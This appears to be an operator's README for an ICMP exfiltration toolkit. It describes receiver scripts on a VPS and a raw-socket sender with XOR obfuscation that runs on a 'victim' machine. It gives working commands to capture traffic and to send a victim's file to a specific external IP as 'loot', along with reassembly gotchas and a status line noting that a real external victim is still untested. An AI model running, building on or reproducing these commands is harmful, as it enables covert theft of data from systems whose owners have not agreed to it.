# ICMP exfil

Full toolchain already lives here (do NOT duplicate): /root/labs/icmp-exfil/
Receiver runs on THIS VPS (eth0). Sender runs on the victim.

Layout:
    server/icmp_receive.sh      capture (tcpdump) then reassemble
    server/icmp_reassemble.py   pcap -> file
    victim/icmp_send.py         raw-socket chunked sender
    victim/xor_crypt.py         light obfuscation layer

## Quick use
1. On VPS (receiver), start capture:
    bash /root/labs/icmp-exfil/server/icmp_receive.sh <victim-ip> loot
2. On victim (needs root for raw socket):
    python3 icmp_send.py <file> 169.58.19.57 512 0.02
3. Back on VPS: Ctrl-C the tcpdump -> reassembles to /tmp/loot.bin

## Gotchas (from the loopback verification)
- NAT rewrites ICMP id -> ordering is by `seq` field, not the id.
- Parse ONLY after tcpdump exits and flushes (script already handles this).
- On checksum mismatch: restart the capture from scratch, don't reuse the pcap.

STATUS: VERIFIED loopback 2026-11-xx — 257 chunks, sha256 match, decrypt round-trip OK.
Not yet tested from a real external victim box over the wire.
